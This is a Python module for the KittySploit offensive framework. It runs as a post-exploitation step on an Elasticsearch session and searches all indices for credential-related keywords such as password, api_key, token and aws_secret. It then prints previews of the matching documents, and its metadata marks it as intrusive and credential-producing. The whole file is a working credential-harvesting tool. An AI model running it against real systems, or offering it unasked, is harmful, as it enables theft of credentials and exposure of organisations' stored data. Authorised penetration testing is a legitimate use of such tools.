#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""Hunt common secret patterns across Elasticsearch indices."""

import json
import re

from kittysploit import *
from lib.protocols.elasticsearch.elasticsearch_client import ElasticsearchClient


SECRET_TERMS = (
    "password",
    "api_key",
    "apikey",
    "secret",
    "token",
    "authorization",
    "private_key",
    "aws_secret",
)


class Module(Post, ElasticsearchClient):
    __info__ = {
        "name": "Elasticsearch Secret Pattern Hunt",
        "description": "Search indices for likely credentials and API tokens",
        "author": "KittySploit Team",
        "session_type": SessionType.ELASTICSEARCH,
        "tags": ["elasticsearch", "secrets", "gather", "post"],
        "agent": {"risk": "intrusive", "approval_required": True, "produces": ["credentials"]},
    }

    index_pattern = OptString("*", "Index pattern to search", False)
    custom_terms = OptString("", "Extra comma-separated keywords", False)
    size = OptInteger(15, "Hits per term", False)
    max_terms = OptInteger(8, "Max search terms to run", False)

    def run(self):
        conn = self.get_elasticsearch_connection()
        terms = list(SECRET_TERMS)
        extra = [t.strip() for t in str(self.custom_terms or "").split(",") if t.strip()]
        terms.extend(extra)
        terms = terms[: max(1, int(self.max_terms or 8))]
        pattern = str(self.index_pattern or "*").strip() or "*"
        per_term = max(1, int(self.size or 15))

        print_info("=" * 80)
        print_status(f"Secret hunt on indices: {pattern}")
        hits_total = 0
        for term in terms:
            body = {
                "query": {
                    "query_string": {
                        "query": term,
                        "default_field": "*",
                        "analyze_wildcard": True,
                    }
                },
                "size": per_term,
                "_source": True,
            }
            try:
                result = conn.search(index=pattern, body=body)
            except Exception as exc:
                print_warning(f"  term '{term}': {exc}")
                continue
            hits = (result.get("hits") or {}).get("hits") or []
            if not hits:
                continue
            hits_total += len(hits)
            print_info(f"\n  term '{term}' -> {len(hits)} hit(s)")
            for i, hit in enumerate(hits[:5], 1):
                src = hit.get("_source", hit)
                preview = json.dumps(src, default=str)[:300]
                print_info(f"    [{i}] _index={hit.get('_index')} {preview}")

        print_info("=" * 80)
        print_success(f"Secret hunt done ({hits_total} hit(s) surfaced)")
        return True